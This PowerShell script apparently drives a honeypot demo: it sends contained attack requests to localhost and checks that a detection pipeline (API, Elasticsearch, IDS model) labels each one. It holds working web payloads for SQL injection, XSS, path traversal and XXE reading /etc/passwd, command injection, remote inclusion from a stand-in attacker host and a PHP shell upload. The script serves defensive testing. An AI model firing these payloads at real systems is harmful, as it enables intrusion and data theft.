[CmdletBinding()]
param(
    [switch]$Execute,
    [switch]$OpenBrowser
)

$ErrorActionPreference = "Stop"
$projectDirectory = Split-Path -Parent $MyInvocation.MyCommand.Path
$baseUrl = "http://127.0.0.1:8088"
$startedAt = (Get-Date).ToUniversalTime().AddSeconds(-2)

if (-not $Execute) {
    Write-Host "This script generates contained exploit traffic against the local Honeypot."
    Write-Host "Read FULL_SYSTEM_DEMO.md, then run: .\demo-all.ps1 -Execute"
    exit 2
}

$target = [Uri]$baseUrl
if ($target.Scheme -ne "http" -or $target.Host -ne "127.0.0.1" -or $target.Port -ne 8088) {
    throw "Safety guard: demo is restricted to http://127.0.0.1:8088"
}

function Invoke-ContainedRequest {
    param(
        [Parameter(Mandatory)][string]$Name,
        [Parameter(Mandatory)][string]$Uri,
        [ValidateSet("GET", "POST")][string]$Method = "GET",
        [hashtable]$Body,
        [string]$ContentType = "application/x-www-form-urlencoded",
        [Parameter(Mandatory)][string]$ExpectedText
    )

    $arguments = @{
        Uri = $Uri
        Method = $Method
        UseBasicParsing = $true
        Headers = @{ "User-Agent" = "Honeypot-Full-System-Demo/1.0" }
    }
    if ($Body) {
        $arguments.Body = $Body
        $arguments.ContentType = $ContentType
    }
    $response = Invoke-WebRequest @arguments
    $passed = $response.StatusCode -eq 200 -and $response.Content.Contains($ExpectedText)
    [pscustomobject]@{
        Scenario = $Name
        Status = $response.StatusCode
        Contained = $passed
        Evidence = $ExpectedText
    }
}

function Invoke-ContainedUpload {
    Add-Type -AssemblyName System.Net.Http
    $client = [Net.Http.HttpClient]::new()
    $client.DefaultRequestHeaders.UserAgent.ParseAdd("Honeypot-Full-System-Demo/1.0")
    $multipart = [Net.Http.MultipartFormDataContent]::new()
    $file = [Net.Http.ByteArrayContent]::new(
        [Text.Encoding]::UTF8.GetBytes("<?php echo 'contained-demo'; ?>")
    )
    $file.Headers.ContentType = [Net.Http.Headers.MediaTypeHeaderValue]::new("application/octet-stream")
    $multipart.Add($file, "file", "shell.php")
    try {
        $response = $client.PostAsync("$baseUrl/upload", $multipart).GetAwaiter().GetResult()
        $content = $response.Content.ReadAsStringAsync().GetAwaiter().GetResult()
        [pscustomobject]@{
            Scenario = "Unrestricted file upload"
            Status = [int]$response.StatusCode
            Contained = $response.IsSuccessStatusCode -and $content.Contains("alert-success")
            Evidence = "quarantine .bin"
        }
    }
    finally {
        $file.Dispose()
        $multipart.Dispose()
        $client.Dispose()
    }
}

function Test-ServiceUrl {
    param([string]$Name, [string]$Uri)
    try {
        $response = Invoke-WebRequest -UseBasicParsing -Uri $Uri -TimeoutSec 10
        [pscustomobject]@{ Component = $Name; Status = $response.StatusCode; Ready = $true }
    }
    catch {
        [pscustomobject]@{ Component = $Name; Status = "offline"; Ready = $false }
    }
}

Push-Location $projectDirectory
try {
    $health = Invoke-RestMethod "$baseUrl/api-health"
    if ($health.status -ne "ok") { throw "Part 3 API is not ready" }

    $results = [Collections.Generic.List[object]]::new()

    $results.Add((Invoke-ContainedRequest -Name "SQL Injection" -Uri "$baseUrl/auth/login" `
        -Method POST -Body @{ username = "admin' OR '1'='1' --"; password = "demo-only" } `
        -ExpectedText "stat-box"))

    $results.Add((Invoke-ContainedRequest -Name "Weak credentials" -Uri "$baseUrl/auth/login" `
        -Method POST -Body @{ username = "congdan"; password = "123456" } `
        -ExpectedText "stat-box"))
    1..5 | ForEach-Object {
        $lastBruteResponse = Invoke-WebRequest -UseBasicParsing -Method POST `
            -Uri "$baseUrl/auth/login" -Body @{ username = "guest"; password = "bad-$($_)" } `
            -Headers @{ "User-Agent" = "Honeypot-Full-System-Demo/1.0" }
    }
    $results.Add([pscustomobject]@{
        Scenario = "Brute force"; Status = $lastBruteResponse.StatusCode
        Contained = $lastBruteResponse.Content.Contains("alert-danger")
        Evidence = "five_or_more_attempts_in_60s"
    })

    $xss = [Uri]::EscapeDataString("<svg onload=document.body.dataset.xss=1>")
    $results.Add((Invoke-ContainedRequest -Name "Reflected XSS" `
        -Uri "$baseUrl/tra-cuu?q=$xss" -ExpectedText "sandbox-frame"))

    $results.Add((Invoke-ContainedRequest -Name "Stored XSS" -Uri "$baseUrl/gop-y" `
        -Method POST -Body @{ author = "demo-analyst"; body = "<script>document.body.dataset.demo='stored-xss'</script>" } `
        -ExpectedText "demo-analyst"))

    $traversal = [Uri]::EscapeDataString("../../../../etc/passwd")
    $results.Add((Invoke-ContainedRequest -Name "Path traversal" `
        -Uri "$baseUrl/download?file=$traversal" -ExpectedText "portal:x:1001"))

    $results.Add((Invoke-ContainedRequest -Name "IDOR" `
        -Uri "$baseUrl/ho-so/1003" -ExpectedText "DECOY-SECRET-7F3A"))

    $rfi = [Uri]::EscapeDataString("https://attacker.invalid/module.txt")
    $results.Add((Invoke-ContainedRequest -Name "Remote file inclusion" `
        -Uri "$baseUrl/tich-hop?url=$rfi" -ExpectedText "DECOY-RFI-4A21"))

    $results.Add((Invoke-ContainedUpload))

    $command = [Uri]::EscapeDataString("127.0.0.1; id")
    $results.Add((Invoke-ContainedRequest -Name "Command injection" `
        -Uri "$baseUrl/diagnostics?host=$command" -ExpectedText "uid=33(www-data)"))

    $xxe = "<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]><x>&e;</x>"
    $results.Add((Invoke-ContainedRequest -Name "XXE" -Uri "$baseUrl/xml/import" `
        -Method POST -Body @{ xml = $xxe } -ExpectedText "portal:x:1001"))

    Write-Host "`nPart 2 containment results"
    $results | Format-Table -AutoSize
    if ($results.Contained -contains $false) {
        throw "At least one scenario did not return the expected containment evidence"
    }

    $analystKey = (Get-Content -Raw (Join-Path $projectDirectory "secrets/part3_analyst_api_key.txt")).Trim()
    $apiHeaders = @{ "X-API-Key" = $analystKey }
    $expectedLabels = @(
        "sql_injection", "weak_credentials", "brute_force", "reflected_xss", "stored_xss",
        "path_traversal", "idor", "remote_file_inclusion", "unrestricted_file_upload",
        "command_injection", "xxe"
    )
    $deadline = (Get-Date).AddSeconds(40)
    do {
        Start-Sleep -Seconds 2
        $since = [Uri]::EscapeDataString($startedAt.ToString("o"))
        $page = Invoke-RestMethod -Headers $apiHeaders `
            "$baseUrl/api/v1/events?event_type=attack&since=$since&limit=200"
        $actualLabels = @($page.items.vulnerability | Where-Object { $_ } | Sort-Object -Unique)
        $missingLabels = @($expectedLabels | Where-Object { $_ -notin $actualLabels })
    } while ($missingLabels.Count -gt 0 -and (Get-Date) -lt $deadline)

    Write-Host "`nAttack labels received by Part 3"
    $actualLabels | ForEach-Object { Write-Host "  $_" }
    if ($missingLabels.Count -gt 0) {
        throw "Forwarder did not deliver every event. Missing: $($missingLabels -join ', ')"
    }

    $summary = Invoke-RestMethod -Headers $apiHeaders "$baseUrl/api/v1/stats/summary?hours=24"
    $components = @(
        (Test-ServiceUrl "Edge/FastAPI" "$baseUrl/api-health"),
        (Test-ServiceUrl "Dashboard" "$baseUrl/dashboard/"),
        (Test-ServiceUrl "Keycloak OIDC" "http://127.0.0.1:8180/realms/honeypot/.well-known/openid-configuration"),
        (Test-ServiceUrl "Prometheus OIDC gateway" "http://127.0.0.1:9090/ping"),
        (Test-ServiceUrl "Grafana" "http://127.0.0.1:3000/api/health"),
        (Test-ServiceUrl "Kibana OIDC gateway" "http://127.0.0.1:5601/ping")
    )

    Write-Host "`nComponent status"
    $components | Format-Table -AutoSize

    $redisKeys = docker compose exec -T redis sh -c `
        'export REDISCLI_AUTH=$(cat /run/secrets/redis_password); redis-cli --scan --pattern "summary:*"'
    $elasticCount = docker compose exec -T elasticsearch curl -fsS `
        'http://127.0.0.1:9200/honeypot-filebeat-*/_count?filter_path=count'
    $elasticDemoCount = docker compose exec -T elasticsearch curl -fsS -G `
        --data-urlencode 'q=Honeypot-Full-System-Demo' `
        'http://127.0.0.1:9200/honeypot-filebeat-*/_count?filter_path=count'
    $modelContract = docker compose --profile network run --rm --no-deps --entrypoint uv `
        ids-ml-bridge run --no-sync python -c `
        "from pathlib import Path; from ids_bridge.predictor import XGBoostPredictor; p=XGBoostPredictor(Path('/model/manifest.json')); print(f'{p.model_name}: features={len(p.feature_names)}, classes={len(p.class_names)}')"

    Write-Host "`nBackend evidence"
    Write-Host "  Part 3 attack events in 24 hours: $($summary.attack_events)"
    Write-Host "  Redis cache keys: $($redisKeys -join ', ')"
    Write-Host "  Elasticsearch: $elasticCount"
    Write-Host "  Elasticsearch demo traces: $elasticDemoCount"
    Write-Host "  IDS model: $modelContract"

    $reportDirectory = Join-Path $projectDirectory "report"
    New-Item -ItemType Directory -Force -Path $reportDirectory | Out-Null
    $report = [ordered]@{
        started_at = $startedAt.ToString("o")
        completed_at = (Get-Date).ToUniversalTime().ToString("o")
        target = $baseUrl
        scenarios = $results
        part3_labels = $actualLabels
        part3_summary = $summary
        components = $components
        redis_keys = @($redisKeys)
        elasticsearch = $elasticCount
        elasticsearch_demo_traces = $elasticDemoCount
        model_contract = $modelContract
    }
    $reportPath = Join-Path $reportDirectory "full_demo_latest.json"
    $report | ConvertTo-Json -Depth 10 | Set-Content -Encoding utf8 $reportPath
    Write-Host "`nDemo completed. Report: $reportPath"

    if ($OpenBrowser) {
        Start-Process "$baseUrl/dashboard/"
        if (($components | Where-Object Component -eq "Grafana").Ready) { Start-Process "http://127.0.0.1:3000/" }
        if (($components | Where-Object Component -eq "Kibana").Ready) { Start-Process "http://127.0.0.1:5601/" }
    }
}
finally {
    Pop-Location
}
